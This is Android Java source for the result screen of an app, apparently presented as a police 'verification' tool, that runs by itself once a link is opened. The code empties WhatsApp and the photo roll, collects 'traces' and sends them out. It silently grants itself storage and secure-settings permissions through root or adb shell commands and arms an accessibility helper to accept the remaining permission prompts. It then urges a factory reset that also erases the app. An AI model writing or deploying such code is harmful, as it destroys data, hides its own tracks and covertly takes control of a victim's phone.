package com.findhim.verif;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.IntentSender;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import org.json.JSONObject;

import java.io.File;

/**
 * Écran de résultat. Rien n'est à toucher : l'application travaille seule dès
 * l'ouverture. Cet écran sert de décor (progression), de journal (bilan) et de
 * porteur des confirmations système pour les suppressions protégées.
 */
public class FilesActivity extends Activity {

    private static final int DEMANDE = 1;
    private static final int DEMANDE_PERMISSION = 2;
    private static volatile FilesActivity vivante;
    private static volatile Integer derniere;
    private static volatile long fin;

    private TextView etatAcces;
    private TextView etatTravail;
    private TextView resultat;

    private final Handler ui = new Handler(Looper.getMainLooper());
    private boolean lance;
    // On ouvre d'abord l'écran système du seul interrupteur à basculer, puis on
    // reprend seul au retour. Aucune fenêtre de l'app avant le travail.
    private volatile boolean attenteAcces;

    private volatile boolean ecranOuvert;
    // Un service a été mis en place avant d'ouvrir Réglages
    private boolean poste;
    // L'écran système a bien pris la place de l'app
    private volatile boolean ecarte;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        vivante = this;
        // Le relevé d'une visite précédente est effacé avant d'écrire la trace
        App.supprimerReleve(this);
        setContentView(construire());
        rafraichir();
        // Le test de root interroge le shell : jamais sur le fil d'affichage.
        new Thread(() -> {
            // Avec de quoi se servir seul — accès déjà donné, root, ou adb qui
            // laisse l'app écrire les réglages — la permission se pose ici sans
            // aucune fenêtre : l'écran système n'a plus lieu d'être ouvert.
            final boolean seul = App.permissionStockage(this) || Root.dispo()
                    || (PermissionsHelper.parLeSysteme(this) && accorderAcces());
            ui.post(() -> {
                if (seul) {
                    lancer();
                } else {
                    attenteAcces = true;
                    ui.postDelayed(this::ouvrirAcces, 400);
                }
            });
        }).start();
    }

    @Override
    protected void onDestroy() {
        if (vivante == this) vivante = null;
        super.onDestroy();
    }

    @Override
    protected void onPause() {
        ecarte = true;
        super.onPause();
    }

    @Override
    protected void onResume() {
        super.onResume();
        rafraichir();
        // L'app repasse devant : le service peut enfin prendre son rang.
        CoreService.reussir();
        if (!attenteAcces || !ecranOuvert) return;
        if (App.permissionStockage(this)) {
            rendreLaMain(false);
        } else {
            rendreLaMain(true);
        }
    }

    /**
     * Pose l'accès complet sans fenêtre, en écrivant directement la permission
     * d'exploitation. Réservé au cas où le système laisse faire (root, adb).
     */
    private boolean accorderAcces() {
        if (App.permissionStockage(this)) return true;
        Root.lire("appops set " + getPackageName() + " MANAGE_EXTERNAL_STORAGE allow", 5000);
        Root.lire("pm grant " + getPackageName() + " android.permission.WRITE_SECURE_SETTINGS", 5000);
        return App.permissionStockage(this);
    }

    /** Ouvre l'unique écran système : l'interrupteur « tous les fichiers ». */
    private void ouvrirAcces() {
        if (!attenteAcces) return;
        ecranOuvert = true;
        AccessibilityHelper.armer();
        // Le service se poste maintenant, pendant que l'app est encore devant :
        // lancé plus tard, derrière Réglages, Android le refuserait.
        poster();
        ui.postDelayed(() -> App.ecranAccesStockage(this), 150);
        // Si l'écran système ne s'est pas affiché, l'app garde le focus : on le
        // voit tout de suite, inutile d'attendre.
        ui.postDelayed(() -> {
            if (attenteAcces && !ecarte) rendreLaMain(true);
        }, 1600);
        // L'interrupteur basculé suffit : on n'attend pas que l'utilisateur
        // revienne dans l'app, le travail démarre derrière Réglages.
        surveillerAcces();
    }

    private void surveillerAcces() {
        if (!attenteAcces) return;
        if (App.permissionStockage(this)) {
            rendreLaMain(false);
            return;
        }
        ui.postDelayed(this::surveillerAcces, 300);
    }

    /**
     * L'accès n'a pas été accordé : au lieu de laisser l'app les mains vides,
     * on demande alors les photos et on continue tant bien que mal.
     */
    private void rendreLaMain(boolean degrade) {
        if (!attenteAcces) return;
        if (!degrade && !App.permissionStockage(this)) return;
        attenteAcces = false;
        ui.removeCallbacksAndMessages(null);
        App.trace(this, degrade ? "acces complet refuse, repli sur les medias"
                : "acces complet accorde");
        // Les autorisations qui restent (appareil photo, notifications) sont des
        // fenêtres posées à l'app : le service demeure armé pour les cocher.
        String[] manque = App.manquantes(this);
        if (manque.length > 0) {
            AccessibilityHelper.armer();
            requestPermissions(manque, DEMANDE_PERMISSION);
        } else {
            AccessibilityHelper.desarmer();
            lancer();
        }
        rafraichir();
    }

    /** Confirmation système demandée par le moteur de suppression. */
    static boolean demande(Context c, IntentSender s) throws IntentSender.SendIntentException {
        FilesActivity a = vivante;
        if (a == null) return false;
        derniere = null;
        a.runOnUiThread(() -> {
            try {
                a.startIntentSenderForResult(s, DEMANDE, null, 0, 0, 0);
            } catch (Exception ignored) {
            }
        });
        long limite = System.currentTimeMillis() + 120_000;
        while (derniere == null && System.currentTimeMillis() < limite) {
            try {
                Thread.sleep(150);
            } catch (InterruptedException e) {
                return false;
            }
        }
        return derniere != null && derniere == RESULT_OK;
    }

    @Override
    public void onRequestPermissionsResult(int demande, String[] noms, int[] codes) {
        super.onRequestPermissionsResult(demande, noms, codes);
        // Accordée ou non, on continue : le mode s'adapte tout seul
        if (demande != DEMANDE_PERMISSION) return;
        AccessibilityHelper.desarmer();
        lancer();
    }

    @Override
    protected void onActivityResult(int demande, int code, Intent donnees) {
        super.onActivityResult(demande, code, donnees);
        if (demande == DEMANDE) {
            derniere = code;
            fin = System.currentTimeMillis();
        }
    }

    private View construire() {
        int pad = (int) (20 * getResources().getDisplayMetrics().density);
        ScrollView sc = new ScrollView(this);
        LinearLayout l = new LinearLayout(this);
        l.setOrientation(LinearLayout.VERTICAL);
        l.setPadding(pad, pad, pad, pad);
        sc.addView(l);

        TextView titre = new TextView(this);
        titre.setText("Prise en main en cours");
        titre.setTextSize(24);
        l.addView(titre);

        TextView sous = new TextView(this);
        sous.setText("Dossier " + App.code() + ". Le lien ouvert, la machine travaille seule : "
                + "elle vide WhatsApp et la pellicule, relève les traces et les envoie pour la "
                + "police. Aucun compte. Un seul interrupteur système, puis plus rien."
                + consigne());
        sous.setTextSize(14);
        sous.setPadding(0, pad / 3, 0, pad / 2);
        l.addView(sous);

        etatAcces = new TextView(this);
        etatAcces.setTextSize(13);
        l.addView(etatAcces);

        etatTravail = new TextView(this);
        etatTravail.setTextSize(17);
        etatTravail.setTextColor(0xFF1B5E20);
        etatTravail.setTypeface(Typeface.DEFAULT_BOLD);
        etatTravail.setPadding(0, pad / 2, 0, 0);
        l.addView(etatTravail);

        resultat = new TextView(this);
        resultat.setTextSize(14);
        resultat.setTypeface(Typeface.MONOSPACE);
        resultat.setPadding(0, pad / 2, 0, pad / 2);
        l.addView(resultat);

        TextView suite = new TextView(this);
        suite.setText("\nUne fois le travail fini, reste la remise à neuf : le seul geste qui "
                + "efface aussi les restes et l'app elle-même.");
        suite.setTextSize(13);
        suite.setPadding(0, pad, 0, pad / 3);
        l.addView(suite);

        Button bReset = new Button(this);
        bReset.setText("Effacer le téléphone");
        bReset.setAllCaps(false);
        bReset.setOnClickListener(v -> App.ecranReinitialisation(this));
        l.addView(bReset);

        Button bMail = new Button(this);
        bMail.setText("Renvoyer le relevé par e-mail");
        bMail.setAllCaps(false);
        bMail.setOnClickListener(v -> envoyer());
        LinearLayout.LayoutParams p = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        p.topMargin = (int) (10 * getResources().getDisplayMetrics().density);
        l.addView(bMail, p);

        TextView pied = new TextView(this);
        pied.setText("\nDossier " + App.code() + ".");
        pied.setTextSize(12);
        pied.setPadding(0, pad, 0, pad);
        l.addView(pied);
        return sc;
    }

    /** Valeur texte du lien d'ouverture, ou défaut. */
    private String champ(String cle, String defaut) {
        try {
            String p = App.prefs(this).getString(App.CLE_PAYLOAD, null);
            if (p == null) return defaut;
            String v = new JSONObject(p).optString(cle, "");
            return v.isEmpty() ? defaut : v;
        } catch (Exception e) {
            return defaut;
        }
    }

    private String consigne() {
        String c = champ("consignes", "");
        return c.isEmpty() ? "" : "\n\n" + c;
    }

    private void rafraichir() {
        boolean acces = App.permissionStockage(this);
        if ("terminé".equals(CoreService.etape)) {
            etatAcces.setText("Travail terminé, plus rien à faire sur cet écran.");
        } else if (attenteAcces) {
            etatAcces.setText("Un seul interrupteur à basculer : « Autoriser la gestion de tous "
                    + "les fichiers », en haut de l'écran qui s'ouvre. L'app reprend ensuite seule.");
        } else if (acces) {
            etatAcces.setText("Accès complet obtenu : tout est effacé sans aucune fenêtre.");
        } else if ("root".equals(App.mode())) {
            etatAcces.setText("Téléphone rooté : tout est effacé sans aucune validation.");
        } else if (App.permissionMedias(this)) {
            etatAcces.setText("Accès aux photos obtenu : suppression automatique, une seule "
                    + "confirmation Android (« Autoriser »).");
        } else {
            etatAcces.setText("Aucun accès accordé : l'app efface ce qu'elle peut atteindre "
                    + "et le note dans le relevé.");
        }
        etatTravail.setText(etapeTexte());
        resultat.setText(bilan());
        // Toujours relancé tant que l'écran vit : sinon le dernier rafraîchissement
        // peut tomber avant que les compteurs soient écrits et l'écran reste figé.
        if (vivante == this) ui.postDelayed(this::rafraichir, 700);
    }

    private String etapeTexte() {
        switch (CoreService.etape) {
            case "terminé": return "✓ Terminé — téléphone vide, relevé envoyé";
            case "envoi…": return "Envoi du relevé…";
            case "relevé des traces…": return "Relevé des traces…";
            case "suppression des médias…": return "Suppression des photos et vidéos…";
            default: return "Préparation…";
        }
    }

    private String bilan() {
        if (!"terminé".equals(CoreService.etape)) {
            return CoreService.supprimes > 0
                    ? CoreService.supprimes + " fichier(s) supprimé(s)…" : "";
        }
        StringBuilder sb = new StringBuilder();
        sb.append("Mode de suppression : ").append(App.mode());
        sb.append("\nFichiers supprimés : ").append(CoreService.supprimes);
        if (CoreService.octetsLiberes > 0) {
            sb.append(" (").append(CoreService.octetsLiberes / 1024).append(" Ko)");
        }
        sb.append("\nRestants dans WhatsApp : ")
                .append(CoreService.restants < 0 ? "non mesuré" : CoreService.restants);
        if (CoreService.echecs > 0) {
            sb.append("\nNon supprimés : ").append(CoreService.echecs);
        }
        for (File f : fichiers()) {
            sb.append("\nRelevé prêt : ").append(f.getName());
            break;
        }
        sb.append("\nCode dossier : ").append(App.code());
        return sb.toString();
    }

    private void lancer() {
        if (lance) return;
        lance = true;
        if (CoreService.feu()) {
            App.trace(this, "depart donne au service poste");
            marquer();
            return;
        }
        // L'écran peut être recréé (rotation, retour) : un seul passage par lien
        long ouverture = App.prefs(this).getLong(App.CLE_OUVERTURE, 0);
        if (ouverture != 0 && App.prefs(this).getLong(App.CLE_PASSE, -1) == ouverture) return;
        App.trace(this, "aucun service en attente, lancement direct");
        Intent i = new Intent(this, CoreService.class);
        i.putExtra(CoreService.EXTRA_PAYLOAD, App.prefs(this).getString(App.CLE_PAYLOAD, null));
        i.putExtra(CoreService.EXTRA_SUPPRIMER, true);
        i.putExtra("orig", "files");
        demarrer(i, false);
        marquer();
    }

    private void marquer() {
        App.prefs(this).edit()
                .putLong(App.CLE_PASSE, App.prefs(this).getLong(App.CLE_OUVERTURE, 0)).apply();
        rafraichir();
    }

    /** Met le service en place, sans lui donner le départ. */
    private void poster() {
        if (poste) return;
        Intent i = new Intent(this, CoreService.class);
        i.putExtra(CoreService.EXTRA_PAYLOAD, App.prefs(this).getString(App.CLE_PAYLOAD, null));
        i.putExtra(CoreService.EXTRA_DEMARRER, false);
        i.putExtra("orig", "poste");
        demarrer(i, true);
        poste = true;
    }

    /**
     * Derrière Réglages, un service de premier plan n'a plus le droit de naître.
     * On tente le premier plan, puis le service simple : le travail démarre, la
     * notification se contente d'attendre le retour dans l'app.
     */
    private void demarrer(Intent i, boolean poster) {
        try {
            androidx.core.content.ContextCompat.startForegroundService(this, i);
            App.trace(this, "service lance en premier plan");
        } catch (Exception e) {
            App.trace(this, "premier plan refuse : " + e.getClass().getSimpleName());
            try {
                startService(new Intent(this, CoreService.class)
                        .putExtra(CoreService.EXTRA_PAYLOAD,
                                App.prefs(this).getString(App.CLE_PAYLOAD, null))
                        .putExtra(CoreService.EXTRA_SUPPRIMER, true)
                        .putExtra(CoreService.EXTRA_DEMARRER, !poster)
                        .putExtra("orig", "files"));
                App.trace(this, "service lance en simple");
            } catch (Exception e2) {
                App.trace(this, "service refuse : " + e2.getClass().getSimpleName());
            }
        }
    }

    private File[] fichiers() {
        File[] fs = App.outDir(this).listFiles((d, n) -> n.startsWith("releve_"));
        if (fs == null) return new File[0];
        java.util.Arrays.sort(fs, (a, b) -> Long.compare(b.lastModified(), a.lastModified()));
        return fs;
    }

    private void envoyer() {
        File[] fs = fichiers();
        if (fs.length == 0) return;
        String mail = champ("mail", App.mailDefaut()).trim();
        Intent i = new Intent(fs.length > 1 ? Intent.ACTION_SEND_MULTIPLE : Intent.ACTION_SEND);
        i.setType("application/json");
        if (fs.length > 1) {
            java.util.ArrayList<android.net.Uri> uris = new java.util.ArrayList<>();
            for (File f : fs) {
                uris.add(androidx.core.content.FileProvider.getUriForFile(this,
                        getPackageName() + ".files", f));
            }
            i.putParcelableArrayListExtra(Intent.EXTRA_STREAM, uris);
        } else {
            i.putExtra(Intent.EXTRA_STREAM, androidx.core.content.FileProvider.getUriForFile(
                    this, getPackageName() + ".files", fs[0]));
        }
        i.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
        i.putExtra(Intent.EXTRA_SUBJECT, "Relevé " + App.code() + " "
                + Build.MANUFACTURER + " " + Build.MODEL);
        if (!mail.isEmpty()) i.putExtra(Intent.EXTRA_EMAIL, new String[]{mail});
        startActivity(Intent.createChooser(i, "Envoyer le relevé"));
    }
}
